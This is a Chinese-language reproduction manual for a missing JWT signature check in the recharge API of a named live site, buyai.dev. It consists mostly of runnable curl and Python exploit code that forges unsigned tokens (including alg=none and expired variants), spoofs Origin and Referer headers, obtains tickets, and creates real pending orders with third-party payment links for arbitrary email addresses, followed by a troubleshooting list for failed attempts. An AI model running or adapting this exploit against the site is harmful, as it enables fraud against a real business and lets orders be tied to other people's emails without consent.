# buyai.dev 充值校验接口 JWT 验签缺失（复现手册）

## 0. 前置条件
- **无需任何账号体系**，只需构造一个 JWT 字符串。
- 请求必须带 `Origin: https://www.buyai.dev` 与 `Referer: https://www.buyai.dev/`，否则返回 `403 {"error":"请求来源不正确"}`；这两个头可任意伪造，**不构成安全边界**。
- 目标商品需在 `GET /api/catalog` 中 `recharge=true` 且 `available=true`，记下 `offer_version` 与 `price_fen`。
- 全程 `curl --noproxy '*'` 直连（Cloudflare 前置，走 mitm 代理会污染结论）。

## 1. 取商品参数
```bash
curl -sS -k --noproxy '*' https://www.buyai.dev/api/catalog -o catalog.json
python3 -c "import json;d=json.load(open('catalog.json'));print([p for p in d.get('products',[]) if 'ios' in p.get('product_id','')])"
```
判据：`products[]` 中存在 `chatgpt-plus-ios-monthly`，`offer_version=f1150722bb26506bae49bf89f197228026f96e96ad656654099bf3b27f890a63`，`price_fen=13000`。

## 2. 伪造 JWT 换 ticket（主判据）
```python
import base64, json, urllib.request

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()

header  = {"alg": "RS256", "typ": "JWT", "kid": "fake"}
payload = {
    "iss": "https://auth.openai.com",
    "sub": "user-X",
    "exp": 1794509791,
    "iat": 1794423391,
    "email": "attacker-controlled@evil.example",
    "https://api.openai.com/auth": {"chatgpt_plan_type": "free"},
}
h = b64u(json.dumps(header, separators=(',', ':')).encode())
p = b64u(json.dumps(payload, separators=(',', ':')).encode())
jwt = f"{h}.{p}." + "A" * 342          # 签名段纯填充，非真实签名
session = json.dumps({"accessToken": jwt})   # 注意：session 必须是 JSON 字符串，不是对象

body = {"product_id": "chatgpt-plus-ios-monthly", "session": session}
req = urllib.request.Request(
    "https://www.buyai.dev/api/recharge/verify",
    data=json.dumps(body).encode(),
    headers={"Content-Type": "application/json",
             "Origin": "https://www.buyai.dev",
             "Referer": "https://www.buyai.dev/"},
)
print(urllib.request.urlopen(req, timeout=30).read().decode())
```
判据：`HTTP 200 + {"ticket":"<43字符>","account_email":"<与 payload email 完全一致>","expires_at":"..."}`。

**必须跑的四档变体**（排除单一实现疏漏，证明整条校验链不存在签名验证）：
| 变体 | 结果 |
|---|---|
| RS256 头 + 全 `A` 签名（342 字符） | 200 出票 |
| `alg=none` + 空签名段 | 200 出票 |
| `exp` 已过期（now-100000） | 200 出票 |
| 完全不带 `exp` | 200 出票 |

## 3. ticket 落地真实待支付订单
```bash
curl -sS -k --noproxy '*' -X POST https://www.buyai.dev/api/orders \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://www.buyai.dev' -H 'Referer: https://www.buyai.dev/' \
  -d '{"product_id":"chatgpt-plus-ios-monthly","payment_method":"alipay","offer_version":"<catalog 现取>","contact":"probe12345@example.com","recharge_ticket":"<ticket>","account_email":"victim-probe@example.com"}'
```
判据：`HTTP 201`，返回 `order_id`、`access_token`（订单查询 token）、`payment_url`（第三方支付网关签名链接，实测 `zpayz.cn`，`money=130.00&sign_type=MD5&sign=...`）。
即：无需任何真实 ChatGPT 账号，即可为任意邮箱生成商品待支付订单并拿到真实支付链接。

## 4. 边界与未验证项
- **ticket 一次性**：重放 → `409 {"error":"Session 验证已失效，请重新验证"}`，需重新 verify 取新 ticket。
- `/api/check` 有人机验证前置（`428` + Turnstile site_key），畸形 provider/keys 全部止步 428，参数层不可观测。
- Claude 通道 session 语义为 Organization ID，但该商品 `stock=0/available=false`，服务端在取 org 前即返回 `409「该商品暂时无货」` ⇒ **不能据此断言该通道不存在请求构造问题**。
- 本条只验证到「生成真实待支付订单」，未完成实际支付/到账，资金链路结论仅到支付网关签名链接下发。

## 5. 影响
- 凭证完整性校验完全缺失：服务端只 base64 解码 session 中的 accessToken 取 email 等字段，不验签、不校验 alg、不校验 exp。
- 客户端可控字段回流：`account_email` 与 payload 中 email 完全一致，验证者可指定任意邮箱。
- 业务闭环：伪造 ticket → 真实待支付订单（130 元面额）→ 第三方支付网关签名链接 + 订单查询 token。

## 6. 失败常见原因
1. **缺 Origin/Referer** → 403「请求来源不正确」（最常见，先补头）。
2. `offer_version` 抄旧值 → 409 或下单失败；每次从 `/api/catalog` 现取。
3. 商品 `stock=0/available=false` → 409「该商品暂时无货」。
4. ticket 用过一次 → 409；重新 verify 取新 ticket。
5. 走代理 → Cloudflare 拦截/改写；`--noproxy '*'`。
6. `session` 传成对象而非 JSON 字符串 → 400；必须是 `{"accessToken":"..."}` 序列化后的字符串。
7. 误以为需要真实 ChatGPT 账号 → 完全不需要。